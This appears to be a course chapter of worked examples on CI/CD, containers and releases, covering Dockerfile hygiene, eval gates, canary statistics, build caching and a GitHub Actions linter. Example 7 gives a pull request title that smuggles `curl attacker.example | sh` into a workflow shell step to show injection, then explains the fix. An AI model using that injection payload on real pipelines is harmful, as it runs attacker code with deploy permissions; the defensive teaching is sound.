# Worked examples: CI/CD, containers and releases

## Example 1. Two Dockerfiles

| Line | Quick | Careful |
|---|---|---|
| Base | `FROM python` | `FROM python:3.12.8-slim-bookworm` |
| Dependencies | `COPY . .` then `pip install` | `COPY requirements.txt .`, `pip install`, then `COPY . .` |
| Secrets | `ENV OPENAI_API_KEY=...` | none; injected at run time |
| User | root | `USER 10001` |
| Start | `CMD python server.py` | `CMD ["gunicorn", "server:app"]` |
| Health | none | `HEALTHCHECK` calling `/health` |

**Scenario.** *"It works, why change it?"* The quick one rebuilds everything on every code change, ships a live key to anyone who can pull it, and cannot shut down cleanly. All three cost more than the twenty minutes the careful one takes.

## Example 2. Does the eval gate block the deploy?

```python
needs = {"test": [], "eval-gate": ["test"], "build": ["test"], "deploy": ["build"]}

def blocked_by(job, needs):
    """Every job that would be skipped if `job` failed."""
    out, frontier = set(), {job}
    while frontier:
        frontier = {j for j, n in needs.items() if set(n) & frontier} - out
        out |= frontier
    return sorted(out)

print("a failing eval gate blocks:", blocked_by("eval-gate", needs))
needs["deploy"] = ["build", "eval-gate"]
print("after the fix:", blocked_by("eval-gate", needs))
```

It prints:

```text
a failing eval gate blocks: []
after the fix: ['deploy']
```

**Scenario.** *The eval gate is red but the release went out.* Nothing depended on it. One line in the deploy job's `needs` fixes that.

## Example 3. Reading a canary

| Checkpoint | Canary requests | Error rate (canary vs base) | p95 (canary vs base) | Thumbs-down (canary vs base) | Decision |
|---|---|---|---|---|---|
| 1 | 60 | 3.3% vs 0.5% | 4.0 s vs 4.2 s | n/a | Hold: too few requests, under the 5% emergency line |
| 2 | 400 | 0.8% vs 0.5% | 4.2 s vs 4.3 s | 3% vs 4% | Hold: under 500 requests |
| 3 | 600 | 0.5% vs 0.5% | 4.1 s vs 4.2 s | 4% vs 4% | Promote |

**Scenario.** *Someone wants to roll back at checkpoint 1 because "errors are six times higher".* Two errors in 60 requests is not evidence yet; the emergency rule is there for a real crash, and the rules say wait.

## Example 4. A release record

| Field | Value |
|---|---|
| Time | 2027-01-06 13:55 |
| Image | `ghcr.io/kora/assist:v2.4.0-9f2c1d9` (digest recorded) |
| Prompts | `refund-v8`, `delivery-v3` |
| Model | `large-2026-11-04` (pinned) |
| Index | `kb-2026-12` |
| Config | `c42` |
| Eval gate | pass, report attached |

**Scenario.** *Complaints start at 14:20.* The record shows what changed at 13:55: the image, one prompt and the config, not the model or the index. Start with the prompt.

## Example 5. Which steps run again?

Chidi changes one line in `app/server.py`, then someone bumps a library in `requirements.txt`. The same two changes go through two Dockerfiles: the quick one that copies everything first, and the careful one that copies `requirements.txt` first (lesson 2, exercise 5).

```python
def rebuilt(lines, changed):
    """Step numbers that run again: a COPY of a changed file, and everything after it."""
    out, dirty = [], False
    for n, line in enumerate(lines, start=1):
        keyword, *words = line.split()
        if keyword == "COPY" and not dirty:
            srcs = words[:-1]
            dirty = any(s == "." or f == s or f.startswith(s.rstrip("/") + "/") for s in srcs for f in changed)
        if dirty:
            out.append(n)
    return out


quick = ["FROM python:3.12.8-slim", "COPY . .", "RUN pip install -r requirements.txt", "USER 10001"]
careful = ["FROM python:3.12.8-slim", "COPY requirements.txt .", "RUN pip install -r requirements.txt",
           "COPY app/ ./app/", "USER 10001"]
seconds = {"FROM": 5, "COPY": 1, "RUN": 180, "USER": 0}

for name, lines in (("quick", quick), ("careful", careful)):
    for change in ({"app/server.py"}, {"requirements.txt"}):
        steps = rebuilt(lines, change)
        cost = sum(seconds[lines[n - 1].split()[0]] for n in steps)
        print(f"{name:8} {sorted(change)[0]:17} reruns steps {steps}: {cost} s")
```

It prints:

```text
quick    app/server.py     reruns steps [2, 3, 4]: 181 s
quick    requirements.txt  reruns steps [2, 3, 4]: 181 s
careful  app/server.py     reruns steps [4, 5]: 1 s
careful  requirements.txt  reruns steps [2, 3, 4, 5]: 182 s
```

**Scenario.** *"Why does every build take three minutes?"* With the quick order, a one-line code change reinstalls every library. With the careful order, the same change costs one second, and only a real change of dependencies pays for the install.

*What if* the team also copies `tests/` and `.git` into the image? With `COPY . .`, every commit changes `.git`, so the cache is always broken. A `.dockerignore` keeps such files out of the build.

## Example 6. Is two errors in sixty evidence?

The canary from example 3, with the counts behind its percentages. For each checkpoint: the gap between the two error rates, and the two-proportion z score (exercise 8), which says how many "standard errors" wide the gap is.

```python
import math


def z_score(base, canary):
    (e1, n1), (e2, n2) = base, canary
    p = (e1 + e2) / (n1 + n2)
    return (e2 / n2 - e1 / n1) / math.sqrt(p * (1 - p) * (1 / n1 + 1 / n2))


checkpoints = [("1", (6, 1140), (2, 60)), ("2", (38, 7600), (3, 400)), ("3", (57, 11400), (3, 600))]
for time, base, canary in checkpoints:
    gap = canary[0] / canary[1] - base[0] / base[1]
    print(f"checkpoint {time}: canary {canary[0]}/{canary[1]}  gap {gap:+.2%}  z {z_score(base, canary):.2f}")

n = math.ceil(2 * 2 ** 2 * 0.01 * 0.99 / 0.01 ** 2)
print("requests to see a 1-point rise from 0.5%:", n)
```

It prints:

```text
checkpoint 1: canary 2/60  gap +2.81%  z 2.60
checkpoint 2: canary 3/400  gap +0.25%  z 0.68
checkpoint 3: canary 3/600  gap +0.00%  z 0.00
requests to see a 1-point rise from 0.5%: 792
```

**Scenario.** *"The z score is 2.6 at checkpoint 1, so we must roll back."* The z score assumes there are enough errors to average over, and 2 errors are not enough: one more or one fewer changes the picture completely. That is why the judge waits for about 500 requests, close to the number on the last line. By checkpoint 3 the gap has disappeared, and the canary is promoted.

*What if* a new release crashes on every tenth request? Then the gap is 10 points, and 50 requests are plenty. This is what the separate emergency rule (at least 50 requests and more than 5% errors) is for.

## Example 7. Reading a workflow like an attacker

Lesson 4 says: pin third-party actions to a full commit SHA, and never paste untrusted text into a shell command. A few lines of Python find both in a workflow (exercise 7 does the full version).

```python
import re

workflow = """permissions:
  contents: read
jobs:
  deploy:
    steps:
      - uses: actions/checkout@v4
      - uses: some-org/setup-cloud@v2
      - uses: some-org/setup-cloud@8f4b7f84864484a7bf31766abe9204da3cbe65b3  # v2.1.0
      - run: echo "Deploying ${{ github.event.pull_request.title }}"
"""
for n, line in enumerate(workflow.splitlines(), start=1):
    m = re.search(r"uses:\s*(\S+)", line)
    if m:
        name, _, version = m.group(1).partition("@")
        owner = name.split("/")[0]
        pinned = re.fullmatch(r"[0-9a-f]{40}", version) is not None
        ok = pinned or owner in ("actions", "github")
        print(f"line {n}: {name:22} {'ok' if ok else 'PIN IT: a tag can be moved'}")
    if "${{ github.event" in line and "run:" in line:
        print(f"line {n}: untrusted text pasted into a shell command")
```

It prints:

```text
line 6: actions/checkout       ok
line 7: some-org/setup-cloud   PIN IT: a tag can be moved
line 8: some-org/setup-cloud   ok
line 9: untrusted text pasted into a shell command
```

**Scenario.** *A pull request titled `x"; curl attacker.example | sh; echo "`.* Line 9 pastes the title into the shell, and the shell runs it, with the deploy job's permissions. Pass the title through an environment variable (`env: TITLE: ${{ github.event.pull_request.title }}`) and use `"$TITLE"` in the command, so it stays text.

*What if* the owner of `some-org/setup-cloud` moves the `v2` tag to new code tomorrow? Line 7 runs it without any review. Line 8 keeps running exactly the commit you read, and the comment still says which version it is.
